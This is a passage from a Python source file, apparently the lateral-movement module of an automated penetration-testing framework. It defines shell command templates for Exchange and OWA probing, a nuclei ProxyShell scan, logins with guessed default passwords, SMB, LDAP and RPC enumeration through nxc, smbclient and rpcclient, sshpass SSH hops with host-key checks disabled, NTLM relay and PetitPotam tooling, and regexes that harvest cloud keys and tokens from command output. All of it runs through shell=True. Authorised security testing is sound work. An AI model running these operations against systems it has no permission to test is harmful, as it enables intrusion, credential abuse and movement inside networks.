            seed_r(),
            ("bash", "{ grep -hE '^open [0-9]+' {outdir}/lateral_low_noise_*.txt 2>/dev/null | sort -u; grep -hE '^[0-9]+/tcp +open' {outdir}/lateral_low_noise_*.txt 2>/dev/null; } > {artifacts}/quiet_ports.txt"),
            ("bash", "cat {artifacts}/quiet_ports.txt >> {tmp}"),
            cl("open"),
        ], artifact=("{artifacts}/quiet_ports.txt", "txt")),
    ])

cap("lateral.exchange-pivot", "EXCHANGE PIVOT",
    "Move through Exchange and OWA surfaces internally",
    "R3", "low", [{"key": "rhost", "type": "target", "required": True},
                   {"key": "username", "type": "username", "required": False, "default": ""},
                   {"key": "password", "type": "password", "required": False, "default": ""}], [
        op("Owa Probe", "lateral_exchange_pivot_owa.txt", [
            seed_r(),
            ("bash", "curl -sk --max-time 15 -o /dev/null -w '%{http_code}\\n' 'https://{rhost}/owa/' >> {tmp} 2>&1"),
            cl("^[0-9]{3}"),
        ], noise="silent"),
        op("Ecp Probe", "lateral_exchange_pivot_ecp.txt", [
            seed_r(),
            ("bash", "curl -sk --max-time 15 -o /dev/null -w '%{http_code}\\n' 'https://{rhost}/ecp/' >> {tmp} 2>&1"),
            cl("^[0-9]{3}"),
        ], noise="silent"),
        op("Autodiscover", "lateral_exchange_pivot_autod.txt", [
            seed_r(),
            ("bash", "curl -sk --max-time 15 'https://{rhost}/autodiscover/autodiscover.xml' >> {tmp} 2>&1"),
            cl("Autodiscover|Error"),
        ], noise="silent"),
        op("Version", "lateral_exchange_pivot_version.txt", [
            seed_r(),
            ("bash", "curl -skI --max-time 15 'https://{rhost}/owa/' >> {tmp} 2>&1"),
            cl("server:|x-owa-version|x-feserver"),
        ], noise="silent"),
        op("Mapi Probe", "lateral_exchange_pivot_mapi.txt", [
            seed_r(),
            ("bash", "curl -sk --max-time 15 -o /dev/null -w '%{http_code}\\n' 'https://{rhost}/mapi/' >> {tmp} 2>&1"),
            cl("^[0-9]{3}"),
        ], noise="silent"),
        op("Ews Probe", "lateral_exchange_pivot_ews.txt", [
            seed_r(),
            ("bash", "curl -sk --max-time 15 -o /dev/null -w '%{http_code}\\n' 'https://{rhost}/EWS/Exchange.asmx' >> {tmp} 2>&1"),
            cl("^[0-9]{3}"),
        ], noise="silent"),
        op("Rpc Ports", "lateral_exchange_pivot_rpc.txt", [
            seed_r(),
            ("nmap", "nmap -Pn -n -p135,443,6001,6002 '{rhost}' >> {tmp} 2>&1"),
            cl("open"),
        ], noise="silent"),
        op("Exchange Templates", "lateral_exchange_pivot_templates.txt", [
            seed_r(),
            ("nuclei", "nuclei -u 'https://{rhost}' -tags exchange,owa,proxyshell -silent -nc >> {tmp} 2>&1"),
            cl("CVE-|proxyshell|vulnerable"),
        ], timeout_class="long"),
        op("Owa Auth", "lateral_exchange_pivot_auth.txt", [
            seed_r(),
            ("bash", "curl -sk --max-time 20 -u '{username}:{password}' -o /dev/null -w '%{http_code}\\n' 'https://{rhost}/owa/' >> {tmp} 2>&1"),
            cl("^[0-9]{3}"),
        ]),
        op("Tls Check", "lateral_exchange_pivot_tls.txt", [
            seed_r(),
            ("bash", "timeout 30 sslscan --no-colour '{rhost}:443' >> {tmp} 2>&1"),
            cl("SSLv|expired|TLSv1\\.[01]"),
        ], noise="silent"),
        op("Exchange Report", "lateral_exchange_pivot_report.txt", [
            seed_r(),
            ("bash", "{ echo \"host={rhost}\"; for p in owa ecp mapi EWS; do printf '%s ' $p; curl -sk -o /dev/null -w '%{http_code}\\n' --max-time 8 \"https://{rhost}/$p/\"; done; } > {artifacts}/exchange.txt"),
            ("bash", "cat {artifacts}/exchange.txt >> {tmp}"),
            cl("host="),
        ], artifact=("{artifacts}/exchange.txt", "txt")),
    ])


WORDLISTS = {
    "users": ["/usr/share/seclists/Usernames/top-usernames-shortlist.txt"],
    "passwords": ["/usr/share/seclists/Passwords/Common-Credentials/10-million-password-list-top-1000.txt",
                  "/usr/share/wordlists/rockyou.txt"],
    "dirs": ["/usr/share/seclists/Discovery/Web-Content/raft-medium-directories.txt",
             "/usr/share/wordlists/dirb/common.txt"],
}

FALLBACKS = {
    "users": ["administrator", "admin", "root", "user", "test", "guest", "svc", "backup"],
    "passwords": ["admin", "password", "Password1", "admin123", "root", "toor", "123456", "changeme", "letmein", "welcome", "qwerty", "Summer2024!", "Winter2024!"],
    "dirs": ["admin", "api", "app", "backup", "config", "console", "dashboard", "debug", "docs", "files", "include", "internal", "logs", "old", "private", "static", "tmp", "upload", "uploads", "vendor"],
}


def pick_wordlist(key, run_dir):
    for path in WORDLISTS.get(key, []):
        if os.path.isfile(path):
            return path
    path = os.path.join(run_dir, "fallback-%s.txt" % key)
    if not os.path.isfile(path):
        with open(path, "w", encoding="utf-8") as f:
            f.write("\n".join(FALLBACKS.get(key, ["index"])) + "\n")
    return path


def latest_payload(hint=""):
    d = payload_dir()
    if not os.path.isdir(d):
        return ""
    items = []
    for name in os.listdir(d):
        if name.startswith("."):
            continue
        path = os.path.join(d, name)
        if not os.path.isfile(path):
            continue
        if hint and hint.lower() not in name.lower():
            continue
        try:
            items.append((os.path.getmtime(path), path))
        except Exception:
            pass
    items.sort(reverse=True)
    return items[0][1] if items else ""


class Ctx:
    def __init__(self, target, inputs, run_dir):
        self.inputs = dict(inputs or {})
        self.run_dir = run_dir
        self.artifacts = os.path.join(run_dir, "artifacts")
        self.payload_dir = payload_dir()
        os.makedirs(run_dir, exist_ok=True)
        os.makedirs(self.artifacts, exist_ok=True)
        os.makedirs(self.payload_dir, exist_ok=True)
        t = (target or "").strip()
        u = t if "://" in t else ("http://" + t if t else "http://127.0.0.1")
        p = urllib.parse.urlsplit(u)
        host = p.hostname or t or "127.0.0.1"
        scheme = p.scheme or "http"
        port = str(p.port or (443 if scheme == "https" else 80))
        iface = primary_iface()
        cidr = ""
        if re.match(r"^\d+\.\d+\.\d+\.\d+$", host):
            cidr = ".".join(host.split(".")[:3]) + ".0/24"
        self.vars = {
            "target": t,
            "url": t if "://" in t else "%s://%s" % (scheme, host),
            "host": host,
            "domain": host,
            "rhost": host,
            "ip": host,
            "cidr": cidr,
            "scheme": scheme,
            "port": port,
            "rport": port,
            "root": "%s://%s" % (scheme, host),
            "base": "%s://%s:%s" % (scheme, host, port),
            "outdir": run_dir,
            "artifacts": self.artifacts,
            "payload_dir": self.payload_dir,
            "lhost": default_lhost(),
            "lport": default_lport(),
            "iface": iface,
            "gateway": "",
            "victim": host,
            "listener": default_lhost(),
            "bind-port": "1080",
            "dest-host": host,
            "dest-port": "445",
            "user": "root",
            "username": "administrator",
            "password": "infected",
            "hash": "",
            "key": "",
            "hosts": "",
            "dns-server": "",
            "cookie": "",
            "proxy": "127.0.0.1:1080",
            "ca": "CORP-CA",
            "template": "ESC1",
            "payload": "",
        }
        for k, v in self.inputs.items():
            if v not in (None, ""):
                self.vars[k] = str(v)
        if not self.vars.get("gateway"):
            try:
                r = subprocess.run(["ip", "route", "show", "default"], capture_output=True, text=True, timeout=5)
                m = re.search(r"via\s+(\d+\.\d+\.\d+\.\d+)", r.stdout or "")
                if m:
                    self.vars["gateway"] = m.group(1)
            except Exception:
                pass
        if not self.vars.get("cidr"):
            self.vars["cidr"] = "10.0.0.0/24"

    def resolve(self, s, hint=""):
        if s is None:
            return ""
        out = str(s)

        def repl(m):
            key = m.group(1)
            if key.startswith("wl:"):
                return pick_wordlist(key[3:], self.run_dir)
            if key == "payload":
                val = self.vars.get("payload") or latest_payload(hint)
                if val and not os.path.isabs(val):
                    cand = os.path.join(self.payload_dir, os.path.basename(val))
                    if os.path.exists(cand):
                        return cand
                return val
            return str(self.vars.get(key, ""))

        return re.sub(r"\{([a-z:_-]+)\}", repl, out)


def store_artifact(src, cap_id, action, target, ext):
    os.makedirs(payload_dir(), exist_ok=True)
    ts = time.strftime("%Y%m%dT%H%M%SZ", time.gmtime())
    name = "__".join([slug(cap_id.split(".")[-1]), slug(action), slug(target or "local"), ts,
                      hashlib.sha1(("%s%s%s" % (cap_id, action, time.time())).encode()).hexdigest()[:6]])
    dst = os.path.join(payload_dir(), name + "." + (ext or "txt").lstrip("."))
    shutil.copy2(src, dst)
    return dst


def run_op(ctx, capdef, opdef):
    out = os.path.join(ctx.run_dir, opdef["out_file"])
    raw = out + ".raw"
    tmp = os.path.join(ctx.run_dir, opdef["out_file"] + ".tmp")
    for p in (out, raw, tmp):
        open(p, "w", encoding="utf-8").close()
    failures = []
    hint = opdef.get("hint") or ""
    if hint and not (ctx.vars.get("payload") or latest_payload(hint)):
        failures.append("payload:none (need %s)" % hint)
    for binary, cmd in opdef["steps"]:
        rendered = ctx.resolve(cmd, hint).replace("{out}", out).replace("{tmp}", tmp)
        with open(raw, "a", encoding="utf-8") as rf:
            rf.write("### PROVIDER: %s\n### CMD: %s\n" % (binary, rendered))
        if binary not in ("clean", "printf") and shutil.which(binary) is None:
            with open(raw, "a", encoding="utf-8") as rf:
                rf.write("### END PROVIDER: %s (exit=127 missing)\n\n" % binary)
            failures.append(binary + ":missing")
            continue
        t0 = time.time()
        try:
            proc = subprocess.run(rendered, shell=True, cwd=ctx.run_dir, text=True,
                                  capture_output=True, timeout=int(opdef["timeout"]))
            rc = proc.returncode
            stdout = proc.stdout or ""
            stderr = proc.stderr or ""
        except subprocess.TimeoutExpired as exc:
            rc = 124
            stdout = exc.stdout or ""
            stderr = "TIMEOUT"
        except Exception as exc:
            rc = 1
            stdout = ""
            stderr = "ERROR %s" % exc
        elapsed = round(time.time() - t0, 2)
        with open(raw, "a", encoding="utf-8") as rf:
            if stdout:
                rf.write(stdout if stdout.endswith("\n") else stdout + "\n")
            if stderr:
                rf.write(stderr if stderr.endswith("\n") else stderr + "\n")
            rf.write("### END PROVIDER: %s (exit=%s elapsed=%ss)\n\n" % (binary, rc, elapsed))
        if rc != 0 and binary != "clean":
            failures.append("%s:exit%s" % (binary, rc))
        if stdout and binary != "clean":
            with open(tmp, "a", encoding="utf-8") as tf:
                tf.write(stdout if stdout.endswith("\n") else stdout + "\n")
    lines = []
    seen = set()
    for src in (tmp, out):
        if not os.path.exists(src):
            continue
        with open(src, "r", encoding="utf-8", errors="ignore") as f:
            for line in f:
                line = line.rstrip()
                if not line:
                    continue
                key = line.lower()
                if key in seen:
                    continue
                seen.add(key)
                lines.append(line)
    header = ["target: %s" % ctx.vars["target"], "action: %s:%s" % (capdef["id"], opdef["name"]),
              "lhost: %s lport: %s" % (ctx.vars["lhost"], ctx.vars["lport"])]
    with open(out, "w", encoding="utf-8") as f:
        f.write("\n".join(header + lines) + "\n")
    artifact = opdef.get("artifact")
    if artifact:
        src = ctx.resolve(artifact[0])
        if os.path.exists(src) and os.path.getsize(src) > 0:
            saved = store_artifact(src, capdef["id"], opdef["name"], ctx.vars.get("target"), artifact[1])
            with open(out, "a", encoding="utf-8") as f:
                f.write("\nartifact_path: %s\nartifact_sha256: %s\n" % (saved, sha256_file(saved)))
            lines.append("artifact_path: " + saved)
    digest = hashlib.sha256(open(out, "rb").read()).hexdigest()
    with open(out + ".sha256", "w", encoding="utf-8") as f:
        f.write(digest + "\n")
    with open(os.path.join(ctx.run_dir, opdef["out_file"] + ".failures.txt"), "w", encoding="utf-8") as f:
        f.write("\n".join(failures) + ("\n" if failures else ""))
    print("\n".join(lines) if lines else "empty_reason: no results for %s:%s" % (capdef["id"], opdef["name"]))
    print("\n[out_file] %s" % out)
    print("[raw_file] %s" % raw)
    print("[sha256] %s" % digest)
    print("[results] %d" % len(lines))
    for line in lines:
        if line.startswith("artifact_path: "):
            print("[artifact] %s" % line.split(": ", 1)[1])
    if failures:
        print("[provider_failures] %s" % ",".join(failures))
    return 0


def _normalize_manifest(m):
    for c in m.get('capabilities', []):
        c['label'] = ' '.join(str(c.get('label','')).upper().split())
        norm_inputs=[]
        for inp in c.get('inputs', []) or []:
            if isinstance(inp,str):
                norm_inputs.append({"key":inp,"type":"text","required":False,"default":"","help":inp})
            elif isinstance(inp,dict):
                if "key" not in inp and "name" in inp:
                    inp["key"]=inp.pop("name")
                norm_inputs.append(inp)
        c['inputs']=norm_inputs
        for o in c.get('operations', []):
            o['name'] = ' '.join(str(o.get('name','')).upper().split())
            if 'label' in o:
                o['label'] = ' '.join(str(o.get('label','')).upper().split())
            nin=[]
            for inp in o.get('inputs', []) or []:
                if isinstance(inp,str):
                    nin.append({"key":inp,"type":"text","required":False,"default":"","help":inp})
                elif isinstance(inp,dict):
                    if "key" not in inp and "name" in inp:
                        inp["key"]=inp.pop("name")
                    nin.append(inp)
            if nin:
                o['inputs']=nin
    return m

def build_manifest():
    providers = {}
    caps = []
    for c in CAPS:
        ops = []
        for o in c["operations"]:
            input_keys = o["inputs"] or [i["key"] for i in c["inputs"]]
            args = ["--run", "--capability", c["id"], "--action", o["name"], "--target", "{target}"]
            for key in input_keys:
                if key == "target":
                    continue
                args += ["--" + key, "{%s}" % key]
            op_inputs = []
            for key in input_keys:
                spec = next((i for i in c.get("inputs",[]) if i.get("key")==key), None)
                if spec:
                    op_inputs.append(spec)
                else:
                    op_inputs.append({"key": key, "type": "text", "required": False, "default": "", "help": key})
            entry = {
                "name": o["name"],
                "label": o["label"],
                "timeout": o["timeout"],
                "parser": o["parser"],
                "out_file": o["out_file"],
                "inputs": op_inputs,
                "runner": RUNNER,
                "binary": BINARY,
                "args": args,
                "output": o["output"],
                "network": o["network"],
                "post": o["post"],
                "post_inputs": o["post_inputs"],
                "success_regex": o["success_regex"],
                "failure_regex": o["failure_regex"],
                "timeout_class": o["timeout_class"],
                "noise": o["noise"],
                "opsec_safe": o["opsec_safe"],
                "idempotent": o["idempotent"],
            }
            for b, _ in o["steps"]:
                if b not in ("clean", "printf"):
                    providers[b] = b
            ops.append(entry)
        caps.append({
            "id": c["id"],
            "phase": c["phase"],
            "label": c["label"],
            "summary": c["summary"],
            "risk": c["risk"],
            "noise": c["noise"],
            "mitre": c["mitre"],
            "platforms": c["platforms"],
            "privileges": c["privileges"],
            "network": c["network"],
            "parser": c["parser"],
            "timeout": c["timeout"],
            "opsec_safe": c["opsec_safe"],
            "schema": c["schema"],
            "requires_artifacts": c["requires_artifacts"],
            "provides": c["provides"],
            "inputs": c["inputs"],
            "operations": ops,
        })
    return {
        "schema": 3,
        "phase": PHASE,
        "capabilities": caps,
        "providers": [{"name": k, "binary": k} for k in sorted(providers)],
    }


def parse_argv(argv):
    out = {}
    i = 0
    while i < len(argv):
        a = argv[i]
        if a.startswith("--"):
            key = a[2:]
            if "=" in key:
                k, v = key.split("=", 1)
                out[k] = v
                i += 1
                continue
            if i + 1 < len(argv) and not argv[i + 1].startswith("--"):
                out[key] = argv[i + 1]
                i += 2
            else:
                out[key] = "true"
                i += 1
            continue
        i += 1
    return out


def find_cap(cid):
    for c in CAPS:
        if c["id"] == cid or norm(c["id"]) == norm(cid):
            return c
    for c in CAPS:
        if norm(cid) in norm(c["id"]):
            return c
    raise SystemExit("unknown capability: %s" % cid)


def find_op(capdef, name):
    for o in capdef["operations"]:
        if o["name"] == name or norm(o["name"]) == norm(name):
            return o
    for o in capdef["operations"]:
        if norm(name) in norm(o["name"]) or norm(o["name"]) in norm(name):
            return o
    raise SystemExit("unknown action: %s for %s" % (name, capdef["id"]))




# ---- v4.0.0 phase advancement runtime ----
V4_SCHEMA_VERSION = 4
V4_RESULT_SCHEMA = "84n.phase.result.v1"
V4_PHASE_ID = "lateral"
V4_ACCEPTS = ['sessions', 'credentials', 'tickets', 'hosts', 'ports', 'internal_services', 'loot']
V4_ADVANCED = {'lateral.network-discovery': [('Pivot Planner', 'lateral/pivot_planner.txt', ['ip route 2>/dev/null | head -20; cat /etc/hosts 2>/dev/null | head -20', 'for h in \'{rhost}\' \'{host}\'; do [ -n "$h" ] && echo "$h"; done | sort -u > {outdir}/targets.txt; cat {outdir}/targets.txt', 'for p in 22 80 443 445 3389 5985 8080; do timeout 2 bash -c "</dev/tcp/{rhost}/$p" 2>/dev/null && echo "reachable {rhost}:$p"; done'])], 'lateral.socks-pivot': [('Tunnel Mesh Orchestrator', 'lateral/tunnel_mesh.txt', ["printf 'lhost=%s lport=%s rhost=%s dest=%s:%s\\n' '{lhost}' '{lport}' '{rhost}' '{dest-host}' '{dest-port}' > {outdir}/tunnel.conf; cat {outdir}/tunnel.conf", "command -v chisel >/dev/null 2>&1 && chisel --version 2>/dev/null | head -2 || echo 'chisel-missing'", 'command -v ssh >/dev/null 2>&1 && ssh -V 2>&1 | head -1; command -v socat >/dev/null 2>&1 && socat -V 2>/dev/null | head -1 || true'])], 'lateral.smb-pivot': [('Protocol Adapter Ladder', 'lateral/protocol_ladder.txt', ['for p in 445 5985 3389 22; do timeout 2 bash -c "</dev/tcp/{rhost}/$p" 2>/dev/null && echo "open {rhost}:$p"; done', "command -v nxc >/dev/null 2>&1 && nxc smb '{rhost}' -u '{username}' -p '{password}' 2>/dev/null | head -20 || true", "command -v smbclient >/dev/null 2>&1 && smbclient -L '//{rhost}/' -U '{username}%{password}' 2>/dev/null | head -20 || true"])], 'lateral.ntlm-relay': [('Coercion Relay Chain', 'lateral/coercion_relay.txt', ["printf 'relay target=%s listener=%s:%s\\n' '{rhost}' '{lhost}' '{lport}'", "command -v ntlmrelayx.py >/dev/null 2>&1 && ntlmrelayx.py --help 2>/dev/null | head -3 || echo 'ntlmrelayx-missing'", "command -v PetitPotam.py >/dev/null 2>&1 && PetitPotam.py --help 2>/dev/null | head -3 || echo 'petitpotam-missing'"])], 'lateral.ad-recon': [('Internal AD Graph Ladder', 'lateral/ad_graph.txt', ["command -v nxc >/dev/null 2>&1 && nxc ldap '{rhost}' -u '{username}' -p '{password}' --users 2>/dev/null | head -40 || true", "command -v ldapsearch >/dev/null 2>&1 && ldapsearch -x -H ldap://{rhost} -b '' -s base namingcontexts 2>/dev/null | head -20 || true", "command -v rpcclient >/dev/null 2>&1 && rpcclient -U '{username}%{password}' '{rhost}' -c 'enumdomusers' 2>/dev/null | head -20 || true"])], 'lateral.ssh-pivot': [('SSH Hop Verification', 'lateral/ssh_hop.txt', ["command -v sshpass >/dev/null 2>&1 && timeout 8 sshpass -p '{password}' ssh -o StrictHostKeyChecking=no -o ConnectTimeout=5 '{username}@{rhost}' 'id; hostname' 2>/dev/null | head -10 || true", 'command -v ssh >/dev/null 2>&1 && ssh -V 2>&1 | head -1'])], 'lateral.internal-web-pivot': [('Internal Web via Proxy', 'lateral/internal_web.txt', ["curl -sk -m 8 -x 'http://{proxy}' 'http://{rhost}/' 2>/dev/null | grep -Eio '<title>[^<]*|server|admin|login' | head -10 || true", 'for p in admin api login .env; do c=$(curl -sk -o /dev/null -w \'%{http_code}\' -m 6 -x \'http://{proxy}\' "http://{rhost}/$p" 2>/dev/null); echo "$c $p"; done'])], 'lateral.lateral-map-report': [('Lateral Path Evidence Packager', 'lateral/lateral_evidence.txt', ["find {outdir} -type f -name '*.txt' 2>/dev/null | sort | head -100", "find {outdir} -type f -name '*.txt' -exec cat {} + 2>/dev/null | grep -Eio '(open|reachable|success|\\[\\+\\]|pivot|session|admin|shell|uid=[0-9]+)' | sort | uniq -c | sort -rn | head -80"])]}

def _v4_slug(s):
    return re.sub(r"[^a-z0-9]+", "_", str(s).lower()).strip("_") or "x"

def _v4_load_bindings(inputs, run_dir):
    inputs = inputs or {}
    spec = inputs.get("input_bindings") or inputs.get("input-bindings") or os.environ.get("E84N_INPUT_BINDINGS", "")
    data = {}
    if spec:
        try:
            if isinstance(spec, str) and os.path.isfile(spec):
                data = json.loads(open(spec, encoding="utf-8").read())
            elif isinstance(spec, str) and spec.strip().startswith("{"):
                data = json.loads(spec)
        except Exception:
            data = {}
    if not data:
        one = inputs.get("input_output") or inputs.get("input-output")
        if one:
            data = {"input_output": one}
    bound = []
    tokens = {}
    bind_dir = os.path.join(run_dir, "bindings")
    if data:
        os.makedirs(bind_dir, exist_ok=True)
    for key, val in (data or {}).items():
        path = ""
        meta = {"input_key": str(key)}
        try:
            if isinstance(val, dict):
                for mk in ("output_id", "source_action", "source_timestamp", "source_capability", "source_phase"):
                    if val.get(mk) is not None:
                        meta[mk] = val.get(mk)
                cand = val.get("path") or val.get("artifact_path") or val.get("file") or val.get("out_file")
                if cand and os.path.isfile(str(cand)):
                    path = str(cand)
                elif cand and os.path.isfile(os.path.join(run_dir, str(cand))):
                    path = os.path.join(run_dir, str(cand))
                elif isinstance(val.get("lines"), list):
                    path = os.path.join(bind_dir, _v4_slug(key) + ".txt")
                    open(path, "w", encoding="utf-8").write("\n".join(str(x) for x in val["lines"]) + "\n")
                elif val.get("json") is not None:
                    path = os.path.join(bind_dir, _v4_slug(key) + ".json")
                    open(path, "w", encoding="utf-8").write(json.dumps(val["json"], indent=2))
            elif isinstance(val, list):
                path = os.path.join(bind_dir, _v4_slug(key) + ".txt")
                open(path, "w", encoding="utf-8").write("\n".join(str(x) for x in val) + "\n")
            elif isinstance(val, str):
                if os.path.isfile(val):
                    path = val
                elif os.path.isfile(os.path.join(run_dir, val)):
                    path = os.path.join(run_dir, val)
                else:
                    path = os.path.join(bind_dir, _v4_slug(key) + ".txt")
                    open(path, "w", encoding="utf-8").write(val + "\n")
        except Exception:
            path = ""
        if path:
            meta["path"] = path
            bound.append(meta)
            sk = re.sub(r"[^A-Za-z0-9]+", "_", str(key)).strip("_")
            base = re.sub(r"_from$", "", sk)
            for tok in (key, "bound_" + sk, "bound_" + sk + "_file", "bound_" + base, "bound_" + base + "_file", base + "_file", key + "_file"):
                tokens[tok] = path
    return bound, tokens

def _v4_apply_bindings(ctx, inputs, run_dir):
    bound, tokens = _v4_load_bindings(inputs, run_dir)
    if hasattr(ctx, "tokens"):
        ctx.tokens.update(tokens)
    if hasattr(ctx, "vars"):
        ctx.vars.update(tokens)
    ctx._v4_bound = bound
    return bound

def _v4_parse_evidence(phase, kind, text):
    lines = [l for l in str(text).splitlines() if l.strip()]
    assets = []
    seen = set()
    def add(k, v, attrs=None):
        v = str(v).strip().strip('",\'')
        if not v or (k, v) in seen:
            return
        seen.add((k, v))
        assets.append({"kind": k, "key": v, "attrs": attrs or {}})
    for line in lines:
        s = line.strip()
        for m in re.findall(r"https?://[^\s'\"<>]+", s):
            add("url", m)
        for m in re.findall(r"\b(?:\d{1,3}\.){3}\d{1,3}\b", s):
            add("ip", m)
        for m in re.findall(r"[A-Za-z0-9._%+-]+@[A-Za-z0-9.-]+\.[A-Za-z]{2,}", s):
            add("email", m)
        for m in re.findall(r"\bCVE-\d{4}-\d{3,7}\b", s):
            add("cve", m)
        for m in re.findall(r"\b(?:[a-zA-Z0-9-]+\.)+[a-zA-Z]{2,}\b", s):
            add("host", m)
        for m in re.findall(r"(?i)(?:uid=\d+\([^)]*\)|root|administrator|SYSTEM|www-data)", s):
            add("proof", m)
        for m in re.findall(r"(AKIA[0-9A-Z]{16}|ASIA[0-9A-Z]{16}|AIza[0-9A-Za-z_\-]{35}|gh[pousr]_[A-Za-z0-9]{20,}|sk_live_[A-Za-z0-9]{16,}|eyJ[A-Za-z0-9_\-]{10,}\.[A-Za-z0-9_\-]{10,})", s):
            add("secret", m)
        for m in re.findall(r"\b(HTB|flag|CTF|picoCTF)\{[^}]{1,200}\}", s):
            add("flag", m)
        if phase in ("exploitation", "escalation", "credentials", "lateral", "persistence"):
            for m in re.findall(r"(?i)\b(valid|success|vulnerable|exploitable|SUCCESS|root|session|open|reachable)\b", s):
                add("indicator", m.lower())
        elif len(s) > 3 and phase in ("payload", "wireless"):
            add("line", s[:220])
    findings = []
    for line in lines:
        s = line.strip()
        if re.search(r"(?i)(vulnerab|exploit|rce|root|admin|valid|success|secret|token|password|flag|inject|ssrf|xss|ssti|shell|session|handshake|wpa|wps)", s):
            findings.append({"title": s[:120], "detail": s[:500], "severity": "info", "confidence": 0.5, "evidence_ref": kind})
    return {"schema_version": "v1", "assets": assets, "findings": findings[:200], "unparsed_count": max(0, len(lines) - len(assets))}

def _v4_kind_for(cap_id):
    return str(cap_id).split(".")[-1].replace("-", "_")

def _v4_bindings_for(cap_id, extra=None):
    b = [{"key": "outputs_from", "type": "output", "mode": "file", "required": False,
          "accepts": {"kinds": V4_ACCEPTS, "phases": ['exploitation', 'escalation', 'credentials', 'recon', 'surface']}}]
    if extra:
        b = list(extra) + b
    return b

def _v4_upgrade_chain(op, parser_id):
    if op.get("chain"):
        return op["chain"]
    steps = []
    raw_steps = op.get("steps")
    if isinstance(raw_steps, list) and raw_steps:
        for idx, item in enumerate(raw_steps):
            name = "step%d" % idx
            tool = "shell"
            if isinstance(item, dict):
                name = str(item.get("name", name)); tool = str(item.get("name", op.get("binary", "shell")))
            elif isinstance(item, (list, tuple)) and len(item) >= 2:
                name = str(item[0]); tool = str(item[0])
            steps.append((name, tool))
    if not steps:
        providers = op.get("providers") or []
        if providers:
            steps = [(str(p), str(p)) for p in providers]
        else:
            steps = [(str(op.get("binary") or "shell"), str(op.get("binary") or "shell"))]
    return [{"name": str(n), "tool": t, "role": "resolve" if i == 0 else "probe", "required": False,
             "continue_on_fail": True, "in": ["{prev}"] if i > 0 else [], "out": "chain/%02d_%s/stdout.txt" % (i, _v4_slug(n)), "parser": parser_id}
            for i, (n, t) in enumerate(steps)]

def _v4_upgrade_manifest(m, phase, phase_dict=None, timeout_class_default="normal"):
    if not isinstance(m, dict):
        return m
    m["schema"] = V4_SCHEMA_VERSION
    m.setdefault("engine_min_version", "2.0.0")
    phase_info = m.get("phase") or phase_dict or {"id": phase, "name": phase.title(), "order": 0}
    if isinstance(phase_info, str):
        phase_info = {"id": phase, "name": phase.title(), "order": 0}
    m["phase"] = phase_info
    parsers = set()
    for cap in m.get("capabilities", []):
        cap["schema"] = V4_SCHEMA_VERSION
        kind = _v4_kind_for(cap.get("id", ""))
        parser_id = phase + "_" + kind + "_json"
        cap["parser"] = parser_id
        cap["phase"] = phase
        for op in cap.get("operations", []):
            op["parser"] = parser_id
            op["phase"] = phase
            op["risk"] = op.get("risk") or cap.get("risk", "R1")
            op["evidence_kind"] = op.get("evidence_kind") or kind
            op["output_contract"] = op.get("output_contract") or {
                "schema": "84n.output.v1", "kind": kind,
                "fields": ["key", "attrs", "evidence_ref"],
                "artifact_roles": ["raw", "normalized", "summary"]}
            op["input_bindings"] = op.get("input_bindings") or _v4_bindings_for(cap.get("id", ""))
            op["chain"] = _v4_upgrade_chain(op, parser_id)
            op["wordlist_refs"] = op.get("wordlist_refs") or []
            op.setdefault("timeout_class", timeout_class_default)
            parsers.add(parser_id)
    m["parsers"] = sorted(parsers)
    return m

def _v4_emit(ctx, capdef, opdef, out, raw, target, steps=None):
    try:
        text = open(out, "r", encoding="utf-8", errors="ignore").read() if os.path.isfile(out) else ""
    except Exception:
        text = ""
    kind = _v4_kind_for(capdef.get("id", ""))
    parser_id = (opdef.get("parser") if opdef.get("parser") not in (None, "", "lines", "json") else V4_PHASE_ID + "_" + kind + "_json")
    parsed = _v4_parse_evidence(V4_PHASE_ID, kind, text)
    digest = hashlib.sha256(text.encode("utf-8", errors="ignore")).hexdigest()
    finished = time.strftime("%Y-%m-%dT%H:%M:%SZ", time.gmtime())
    artifacts = [{"kind": kind, "path": os.path.relpath(out, ctx.run_dir) if out else "", "lines": len([l for l in text.splitlines() if l.strip()]), "size": os.path.getsize(out) if out and os.path.isfile(out) else 0, "sha256": digest, "parser": parser_id}]
    if raw and os.path.isfile(raw):
        artifacts.append({"kind": "raw", "path": os.path.relpath(raw, ctx.run_dir), "size": os.path.getsize(raw)})
    outputs = [{"kind": kind, "schema": "84n.output.v1", "parser_id": parser_id,
                "path": artifacts[0]["path"], "preview": text[:4000], "tags": [V4_PHASE_ID, kind],
                "parsed": parsed, "artifacts": artifacts}]
    st = steps if steps is not None else _v4_upgrade_chain(opdef, parser_id)
    status = "done" if text.strip() and not text.startswith("empty_reason:") else "partial"
    envelope = {
        "schema": V4_RESULT_SCHEMA, "phase": V4_PHASE_ID,
        "capability_id": capdef.get("id", ""), "action": opdef.get("name", ""),
        "target": target or "", "status": status,
        "exit_code": 0 if status == "done" else 1,
        "started_at": finished, "finished_at": finished, "duration_ms": 0,
        "steps": st, "artifacts": artifacts, "outputs": outputs,
        "parsed": parsed, "input_outputs": getattr(ctx, "_v4_bound", []),
        "errors": [], "output_contract": opdef.get("output_contract", {}),
    }
    try:
        rp = os.environ.get("E84N_RESULT_PATH", "").strip() or os.path.join(ctx.run_dir, "result.json")
        os.makedirs(os.path.dirname(rp), exist_ok=True)
        open(rp, "w", encoding="utf-8").write(json.dumps(envelope, indent=2))
        open(os.path.join(ctx.run_dir, "outputs.json"), "w", encoding="utf-8").write(json.dumps({
            "schema": "84n.outputs.v1", "phase": V4_PHASE_ID,
            "capability_id": capdef.get("id", ""), "action": opdef.get("name", ""),
            "target": target or "", "created_at": finished,
            "outputs": outputs, "input_outputs": getattr(ctx, "_v4_bound", []),
        }, indent=2))
    except Exception:
        pass
    return envelope

def _v4_selftest():
    m = manifest() if "manifest" in globals() and callable(globals().get("manifest")) else build_manifest() if "build_manifest" in globals() else MANIFEST
    caps = m.get("capabilities", [])
    ops = [o for c in caps for o in c.get("operations", [])]
    errors = []
    if m.get("schema") != 4: errors.append("schema != 4")
    if any(not o.get("chain") for o in ops): errors.append("missing chain")
    if any(not o.get("input_bindings") for o in ops): errors.append("missing input_bindings")
    if any(not o.get("parser") for o in ops): errors.append("missing parser")
    names = {o.get("name") for o in ops}
    for adv in V4_ADVANCED.values():
        for item in adv:
            if item[0].upper() not in names and item[0] not in names:
                errors.append("advanced missing: " + item[0])
    parsed = _v4_parse_evidence(V4_PHASE_ID, "x", "https://x.test 1.2.3.4 CVE-2024-1234 root")
    if not any(a["kind"] == "cve" for a in parsed["assets"]): errors.append("parser fixture")
